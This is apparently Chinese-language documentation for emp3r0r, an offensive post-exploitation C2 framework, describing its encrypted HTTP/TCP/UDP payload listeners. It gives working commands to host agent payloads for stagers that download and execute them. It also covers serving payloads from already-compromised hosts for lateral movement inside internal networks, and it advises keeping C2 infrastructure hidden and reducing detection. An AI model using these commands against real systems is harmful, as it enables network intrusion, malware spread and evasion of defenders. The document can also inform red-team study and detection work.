# emp3r0r 监听器：概述与使用场景

emp3r0r 框架提供多种协议的监听器，用于提供 payload 服务：

1. **HTTP AES 压缩**：带有 AES 加密和压缩的 HTTP
2. **TCP AES 压缩**：带有 AES 加密和压缩的原始 TCP
3. **UDP AES 压缩**：带有 AES 加密和压缩的 UDP 数据报

## 功能特点

- **独立监听器程序**：可在任何系统上部署的独立程序 ([core/cmd/listener](https://github.com/jm33-m0/emp3r0r/tree/master/core/cmd/listener))。
- **Agent 端 Listener 模块**：集成在 emp3r0r agent 中的内置 `listener` 模块，用于在已陷落目标上进行横向移动和内网 payload 投递。

## 何时使用监听器

### 分阶段 Payload 投递（初始部署）

- **推荐部署方式**：将独立监听器部署在*非 C2 服务器*的系统上，以提高操作安全性。
- **最佳配置**：使用 `http_aes_compressed` 监听器以增强安全性和 HTTP 协议兼容性。
- **Stager**：使用 [Linux Stager](<Linux-Stager-(zh‐CN).md>) 下载并执行 payload。
  - stager 源代码位于 [`core/modules/stager/stager.c`](https://github.com/jm33-m0/emp3r0r/blob/master/core/modules/stager/stager.c)。
  - 在 Makefile 中使用 `LISTENER_TYPE` 设置为 HTTP、TCP 或 UDP 来构建对应的 stager。

### 横向移动中的 Payload 投递（Agent 端）

- **适用场景**：当 C2 连接较慢且需要在内网中快速部署 agent 时。
- **工作流程**：
  1. 将 emp3r0r agent payload（如可执行文件或共享库）上传到已陷落的主机。
  2. 在已陷落主机上使用控制台启用 `listener` 模块。
  3. Agent 将直接在内网中提供 payload 服务给其他主机，无需通过外部 C2 下载。
  4. 构建相应的 stager，使其连接到 agent 的监听器而非外部基础设施。

## 使用方法

### 独立监听器

如果您使用 `build.sh --install` 安装了 emp3r0r，监听器将以 `emp3r0r-listener` 的形式在您的 PATH 中可用。

```bash
# HTTP 监听器（默认）
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type http

# TCP 监听器
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type tcp

# UDP 监听器
emp3r0r-listener --stager /path/to/agent --port 8080 --key my_secret_key --type udp
```

否则，您可以手动编译它：

```bash
cd core/cmd/listener
go build -o listener
./listener --stager /path/to/agent --port 8080 --key my_secret_key --type http
```

> **注意**：独立监听器是初始访问的首选，因为它可以保持您的 C2 基础设施隐藏且临时性部署。

### Agent 端 Listener 模块

在 emp3r0r 控制台中，在已陷落的 agent 上运行监听器：

```bash
use listener
set listener http_aes_compressed  # 或 tcp_aes_compressed, udp_aes_compressed
set port 8080
set payload /tmp/agent
set compression on
set passphrase my_secret_key
run
```

这样可以直接从已陷落的机器托管 payload，减少检测并提高传输速度，实现横向移动。


